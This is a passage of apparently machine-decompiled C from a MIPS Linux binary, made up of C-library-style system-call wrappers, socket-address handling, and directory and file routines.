    *(undefined4 *)(puVar1 + 0x54) = 0;
  }
  return;
}

// ---- FUN_0040be60 @ 0040be60 ----

undefined4 FUN_0040be60(undefined4 param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  undefined *puVar3;
  code *pcVar4;
  
  (*(code *)(PTR_LAB_00468b60 + -0x4310))();
  puVar3 = PTR_FUN_0046923c;
  (*(code *)PTR_FUN_0046923c)(param_1,param_2);
  (*(code *)(*(int *)(puVar3 + 0x5ccb4) + -0x4310))();
  pcVar4 = *(code **)(puVar3 + 0x5d1b8);
  (*pcVar4)(param_1,param_2);
  uVar1 = 0xffa;
  syscall(0);
  if (param_4 != 0) {
    puVar2 = (undefined4 *)(**(code **)(pcVar4 + 0x5cf48))();
    *puVar2 = 0xffa;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040beac @ 0040beac ----

undefined4 FUN_0040beac(undefined4 param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  undefined *puVar3;
  
  (*(code *)(PTR_LAB_00468b60 + -0x4310))();
  puVar3 = PTR_FUN_00469064;
  (*(code *)PTR_FUN_00469064)(param_1,param_2);
  uVar1 = 0xffa;
  syscall(0);
  if (param_4 != 0) {
    puVar2 = (undefined4 *)(**(code **)(puVar3 + 0x5cf48))();
    *puVar2 = 0xffa;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040bf00 @ 0040bf00 ----

undefined4 FUN_0040bf00(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xffa;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xffa;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040bf80 @ 0040bf80 ----

undefined4 FUN_0040bf80(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1069;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1069;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c000 @ 0040c000 ----

void FUN_0040c000(void)

{
  (*(code *)(PTR_LAB_00468b60 + -0x4080))();
  return;
}

// ---- FUN_0040c02c @ 0040c02c ----

void FUN_0040c02c(void)

{
  (*(code *)(PTR_LAB_00468b60 + -0x4080))();
  return;
}

// ---- FUN_0040c078 @ 0040c078 ----

undefined4 FUN_0040c078(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1068;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1068;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c0f8 @ 0040c0f8 ----

void FUN_0040c0f8(void)

{
  (*(code *)(PTR_LAB_00468b60 + -0x3f88))();
  return;
}

// ---- FUN_0040c124 @ 0040c124 ----

void FUN_0040c124(void)

{
  (*(code *)(PTR_LAB_00468b60 + -0x3f88))();
  return;
}

// ---- FUN_0040c170 @ 0040c170 ----

void FUN_0040c170(int *param_1,int param_2)

{
  if (*param_1 != param_2) {
    *param_1 = param_2;
  }
  return;
}

// ---- FUN_0040c190 @ 0040c190 ----

int FUN_0040c190(undefined4 param_1,undefined4 *param_2,undefined4 *param_3)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  undefined4 local_50;
  undefined4 local_4c;
  undefined1 auStack_48 [16];
  undefined4 local_38;
  undefined4 local_30;
  undefined4 local_2c;
  undefined1 auStack_28 [16];
  undefined4 local_18;
  
  if (param_2 == (undefined4 *)0x0) {
    puVar3 = (undefined4 *)0x0;
  }
  else {
    local_4c = param_2[1];
    (*(code *)PTR_FUN_00469090)(auStack_48,param_2 + 2,0x10);
    local_38 = param_2[0x22];
    local_50 = *param_2;
    puVar3 = &local_50;
  }
  puVar4 = (undefined4 *)0x0;
  if (param_3 != (undefined4 *)0x0) {
    puVar4 = &local_30;
  }
  iVar2 = (*(code *)PTR_FUN_00468fa8)(param_1,puVar3,puVar4,0x10);
  puVar1 = PTR_FUN_00469090;
  if (param_3 != (undefined4 *)0x0) {
    if (-1 < iVar2) {
      param_3[1] = local_2c;
      (*(code *)puVar1)(param_3 + 2,auStack_28,0x80);
      *param_3 = local_30;
      param_3[0x22] = local_18;
    }
  }
  return iVar2;
}

// ---- FUN_0040c280 @ 0040c280 ----

void FUN_0040c280(void)

{
  (*(code *)PTR_FUN_00468dfc)();
  return;
}

// ---- FUN_0040c2b0 @ 0040c2b0 ----
undefined4 FUN_0040c2b0(int param_1,int param_2,undefined4 param_3,int param_4)

{
  undefined4 uVar1;
  
  uVar1 = 0x16;
  if ((param_1 != 0) && (param_2 != 0)) {
    *(int *)(param_2 + -0x20) = param_1;
    *(int *)(param_2 + -0x1c) = param_4;
    uVar1 = 0x1018;
    syscall(0);
    if (param_4 == 0) {
      return uVar1;
    }
  }
  uVar1 = (*(code *)PTR_FUN_00468ff8)(uVar1);
  return uVar1;
}

// ---- FUN_0040c360 @ 0040c360 ----

undefined4 FUN_0040c360(undefined4 *param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined4 uVar1;
  undefined4 in_v1;
  
  syscall(0);
  if (param_4 == 0) {
    *param_1 = 0xfca;
    param_1[1] = in_v1;
    return 0;
  }
  uVar1 = (*(code *)PTR_FUN_00468ff8)(0xfca);
  return uVar1;
}

// ---- FUN_0040c3a0 @ 0040c3a0 ----

undefined4 FUN_0040c3a0(undefined4 param_1,int param_2,undefined4 param_3,int param_4)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  
  if (param_2 - 0x21U < 3) {
    uVar1 = (*(code *)PTR_FUN_00469008)();
  }
  else {
    uVar1 = 0xfd7;
    syscall(0);
    if (param_4 != 0) {
      puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar2 = 0xfd7;
      uVar1 = 0xffffffff;
    }
  }
  return uVar1;
}

// ---- FUN_0040c430 @ 0040c430 ----

undefined4 FUN_0040c430(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0x107c;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x107c;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040c4a0 @ 0040c4a0 ----

undefined4 FUN_0040c4a0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1062;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1062;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c500 @ 0040c500 ----

void FUN_0040c500(undefined4 param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined4 *puVar1;
  
  do {
    do {
      syscall(0);
    } while (param_4 == 0);
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)(param_1);
    *puVar1 = 0xfa1;
  } while( true );
}

// ---- FUN_0040c550 @ 0040c550 ----

undefined4 FUN_0040c550(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0xfac;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0xfac;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040c5b0 @ 0040c5b0 ----

undefined4 FUN_0040c5b0(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0xfaf;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0xfaf;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040c610 @ 0040c610 ----

undefined4 FUN_0040c610(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfa6;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfa6;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c670 @ 0040c670 ----

undefined4 FUN_0040c670(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfc9;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfc9;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c6d0 @ 0040c6d0 ----

undefined4 FUN_0040c6d0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfa2;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfa2;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c730 @ 0040c730 ----

undefined4 FUN_0040c730(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1016;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1016;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c790 @ 0040c790 ----

undefined4 FUN_0040c790(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0xfd1;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0xfd1;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040c7f0 @ 0040c7f0 ----

int FUN_0040c7f0(void)

{
  int iVar1;
  
  iVar1 = 0x10000;
  if (*(int *)PTR_DAT_00468e90 != 0) {
    iVar1 = *(int *)PTR_DAT_00468e90;
  }
  return iVar1;
}

// ---- FUN_0040c820 @ 0040c820 ----

undefined4 FUN_0040c820(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfb4;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfb4;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c880 @ 0040c880 ----

undefined4 FUN_0040c880(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfe0;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfe0;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c8e0 @ 0040c8e0 ----

undefined4 FUN_0040c8e0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfec;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfec;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c940 @ 0040c940 ----

undefined4 FUN_0040c940(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfee;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfee;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040c9a0 @ 0040c9a0 ----

undefined4 FUN_0040c9a0(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0xfc5;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0xfc5;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040ca00 @ 0040ca00 ----
longlong FUN_0040ca00(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  int iVar2;
  undefined1 auStackX_0 [16];
  
  syscall(0);
  iVar2 = 0x102c;
  if (auStackX_0 != (undefined1 *)0x18) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)(0x102c,param_3,param_4);
    iVar2 = -1;
    *puVar1 = 0x102c;
  }
  return (longlong)iVar2;
}

// ---- FUN_0040cab0 @ 0040cab0 ----

undefined4 FUN_0040cab0(int param_1,int param_2,undefined4 param_3,int param_4)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  undefined *puVar3;
  
  if (*(int *)(param_1 + 0x68) != 0) {
    (*(code *)PTR_FUN_0046912c)(3,param_1 + 0x6c,0);
  }
  if (param_2 == 0) {
    param_2 = 1;
  }
  puVar3 = PTR_FUN_004692e4;
  (*(code *)PTR_FUN_004692e4)(param_1,param_2);
  uVar1 = 0xfb3;
  syscall(0);
  if (param_4 != 0) {
    puVar2 = (undefined4 *)(**(code **)(puVar3 + 0x5c328))();
    *puVar2 = 0xfb3;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cb20 @ 0040cb20 ----

undefined4 FUN_0040cb20(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfb3;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfb3;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cb80 @ 0040cb80 ----

undefined4 FUN_0040cb80(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1030;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1030;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cbe0 @ 0040cbe0 ----

undefined4 FUN_0040cbe0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xffb;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xffb;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cc40 @ 0040cc40 ----

undefined4 FUN_0040cc40(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1046;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1046;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cca0 @ 0040cca0 ----

undefined4 FUN_0040cca0(undefined4 param_1,uint param_2,undefined4 param_3,int param_4)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  
  uVar2 = 0;
  if ((param_2 & 0x100) != 0) {
    uVar2 = param_3;
  }
  syscall(0);
  uVar3 = 0xfa5;
  if (param_4 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)(param_1,param_2,uVar2);
    *puVar1 = 0xfa5;
    uVar3 = 0xffffffff;
  }
  return uVar3;
}

// ---- FUN_0040cd1c @ 0040cd1c ----

void FUN_0040cd1c(undefined4 param_1,undefined4 param_2)

{
  (*(code *)PTR_FUN_00468b64)(param_1,0x301,param_2);
  return;
}

// ---- FUN_0040cd40 @ 0040cd40 ----

void FUN_0040cd40(undefined4 param_1,uint param_2,undefined4 param_3)

{
  undefined4 uVar1;
  
  uVar1 = 0;
  if ((param_2 & 0x100) != 0) {
    uVar1 = param_3;
  }
  (*(code *)PTR_FUN_00468b64)(param_1,param_2 | 0x2000,uVar1);
  return;
}

// ---- FUN_0040cda0 @ 0040cda0 ----

undefined4 FUN_0040cda0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfbd;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfbd;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040ce00 @ 0040ce00 ----

undefined4 FUN_0040ce00(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x105c;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x105c;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040ce60 @ 0040ce60 ----

undefined4 FUN_0040ce60(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfa3;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfa3;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cec0 @ 0040cec0 ----

undefined4 FUN_0040cec0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xff5;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xff5;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cf20 @ 0040cf20 ----

undefined4 FUN_0040cf20(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1043;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1043;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cf80 @ 0040cf80 ----

undefined4 FUN_0040cf80(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1044;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1044;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040cfe0 @ 0040cfe0 ----

undefined4 FUN_0040cfe0(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0x103f;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x103f;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040d040 @ 0040d040 ----

undefined4 FUN_0040d040(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0x1041;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x1041;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040d0a0 @ 0040d0a0 ----

undefined4 FUN_0040d0a0(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0x1040;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x1040;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040d100 @ 0040d100 ----

undefined4 FUN_0040d100(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1042;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1042;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040d160 @ 0040d160 ----

undefined4 FUN_0040d160(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x102e;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x102e;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040d1e0 @ 0040d1e0 ----

undefined4 FUN_0040d1e0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0x1001;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0x1001;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040d240 @ 0040d240 ----

undefined4 FUN_0040d240(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfeb;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfeb;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040d2a0 @ 0040d2a0 ----

undefined4 FUN_0040d2a0(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfe2;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfe2;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040d300 @ 0040d300 ----

undefined4 FUN_0040d300(int param_1,int param_2)

{
  undefined4 *puVar1;
  
  if ((param_2 == 0) || (param_1 - 1U < 3)) {
    syscall(0);
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x1063;
  }
  else {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x16;
  }
  return 0xffffffff;
}

// ---- FUN_0040d3a0 @ 0040d3a0 ----

undefined4 FUN_0040d3a0(undefined4 param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0x1067;
  if (param_4 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)(param_1,0x10);
    *puVar1 = 0x1067;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040d400 @ 0040d400 ----

undefined4 FUN_0040d400(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfad;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfad;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040d460 @ 0040d460 ----

undefined4 FUN_0040d460(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfaa;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfaa;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040d4c0 @ 0040d4c0 ----

void FUN_0040d4c0(undefined4 param_1)

{
  (*(code *)PTR_FUN_00468ff0)(0xffffffff,param_1,0,0);
  return;
}

// ---- FUN_0040d4f0 @ 0040d4f0 ----

undefined4 FUN_0040d4f0(void)

{
  undefined4 *puVar1;
  int in_a3;
  undefined4 uVar2;
  
  syscall(0);
  uVar2 = 0x1012;
  if (in_a3 != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x1012;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_0040d550 @ 0040d550 ----

void FUN_0040d550(void)

{
  (*(code *)PTR_FUN_00468ff0)();
  return;
}

// ---- FUN_0040d570 @ 0040d570 ----

undefined4 FUN_0040d570(void)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  int in_a3;
  
  uVar1 = 0xfa4;
  syscall(0);
  if (in_a3 != 0) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar2 = 0xfa4;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_0040d5d0 @ 0040d5d0 ----

undefined4 FUN_0040d5d0(int *param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  int iVar4;
  undefined1 auStack_28 [16];
  
  if (*param_1 == -1) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    uVar3 = 0xffffffff;
    *puVar2 = 9;
  }
  else {
    (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,param_1 + 6);
    (*(code *)PTR_FUN_0046934c)(param_1 + 6);
    puVar1 = PTR_FUN_00469214;
    iVar4 = *param_1;
    *param_1 = -1;
    (*(code *)puVar1)(auStack_28,1);
    (*(code *)PTR_FUN_00468d34)(param_1[3]);
    (*(code *)PTR_FUN_00468d34)(param_1);
    uVar3 = (*(code *)PTR_FUN_00468b68)(iVar4);
  }
  return uVar3;
}

// ---- FUN_0040d700 @ 0040d700 ----

int * FUN_0040d700(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  undefined4 *puVar3;
  int *piVar4;
  undefined4 uVar5;
  undefined1 auStack_a8 [84];
  uint local_54;
  
  iVar1 = (*(code *)PTR_FUN_00468b64)(param_1,0x10080);
  if (-1 < iVar1) {
    iVar2 = (*(code *)PTR_FUN_00468e68)(iVar1,auStack_a8);
    if ((-1 < iVar2) && (iVar2 = (*(code *)PTR_FUN_00468b6c)(iVar1,2,1), -1 < iVar2)) {
      piVar4 = (int *)(*(code *)PTR_FUN_00469260)(0x30);
      if (piVar4 != (int *)0x0) {
        *piVar4 = iVar1;
        piVar4[4] = 0;
        piVar4[2] = 0;
        piVar4[1] = 0;
        piVar4[5] = local_54;
        if (local_54 < 0x200) {
          piVar4[5] = 0x200;
        }
        iVar2 = (*(code *)PTR_FUN_00469168)(1,piVar4[5]);
        piVar4[3] = iVar2;
        if (iVar2 != 0) {
          (*(code *)PTR_FUN_00469274)(piVar4 + 6,0);
          return piVar4;
        }
        (*(code *)PTR_FUN_00468d34)(piVar4);
      }
      (*(code *)PTR_FUN_00468b68)(iVar1);
      puVar3 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar3 = 0xc;
      return (int *)0x0;
    }
    puVar3 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    uVar5 = *puVar3;
    (*(code *)PTR_FUN_00468b68)(iVar1);
    *puVar3 = uVar5;
  }
  return (int *)0x0;
}

// ---- FUN_0040d8a0 @ 0040d8a0 ----

int * FUN_0040d8a0(undefined4 *param_1)

{
  int iVar1;
  int *piVar2;
  undefined1 auStack_20 [16];
  
  (*(code *)PTR_FUN_00468fdc)(auStack_20,PTR_FUN_00469164,param_1 + 6);
  (*(code *)PTR_FUN_0046934c)(param_1 + 6);
  do {
    if ((uint)param_1[2] <= (uint)param_1[1]) {
      iVar1 = (*(code *)PTR_FUN_00469334)(*param_1,param_1[3],param_1[5]);
      piVar2 = (int *)0x0;
      if (iVar1 < 1) break;
      param_1[2] = iVar1;
      param_1[1] = 0;
    }
    piVar2 = (int *)(param_1[1] + param_1[3]);
    param_1[1] = param_1[1] + (uint)*(ushort *)(piVar2 + 2);
    param_1[4] = piVar2[1];
  } while (*piVar2 == 0);
  (*(code *)PTR_FUN_00469214)(auStack_20,1);
  return piVar2;
}

// ---- FUN_0040d9a0 @ 0040d9a0 ----

uint FUN_0040d9a0(void)

{
  int local_18;
  int local_14;
  
  (*(code *)PTR_FUN_004690f4)(&local_18);
  return (local_18 + local_14) * 10000 & 0x7fffffff;
}

// ---- FUN_0040da10 @ 0040da10 ----

undefined4 FUN_0040da10(ushort *param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  undefined1 auStack_38 [16];
  undefined1 auStack_28 [16];
  
  iVar6 = *(int *)(param_1 + 0x1a);
  if (iVar6 == 0) {
    (*(code *)PTR_FUN_00468fdc)(auStack_38,PTR_FUN_00469164,param_1 + 0x1c);
    (*(code *)PTR_FUN_0046934c)(param_1 + 0x1c);
  }
  uVar5 = 0;
  if ((*param_1 & 0x40) != 0) {
    uVar5 = (*(code *)PTR_FUN_00468e74)(param_1);
  }
  iVar4 = (*(code *)PTR_FUN_00468b68)(*(undefined4 *)(param_1 + 2));
  puVar3 = PTR_FUN_00469164;
  puVar2 = PTR_FUN_00468fdc;
  puVar1 = PTR_DAT_00468e10;
  if (iVar4 < 0) {
    uVar5 = 0xffffffff;
  }
  param_1[2] = 0xffff;
  param_1[3] = 0xffff;
  (*(code *)puVar2)(auStack_28,puVar3,puVar1);
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468e10);
  puVar1 = PTR_FUN_00469214;
  *(int *)PTR_DAT_004693ac = *(int *)PTR_DAT_004693ac + 1;
  (*(code *)puVar1)(auStack_28,1);
  *param_1 = *param_1 & 0x6000 | 0x30;
  if (iVar6 == 0) {
    (*(code *)PTR_FUN_00469214)(auStack_38,1);
  }
  if ((*param_1 & 0x4000) != 0) {
    (*(code *)PTR_FUN_00468d34)(*(undefined4 *)(param_1 + 4));
  }
  (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,PTR_DAT_00468e10);
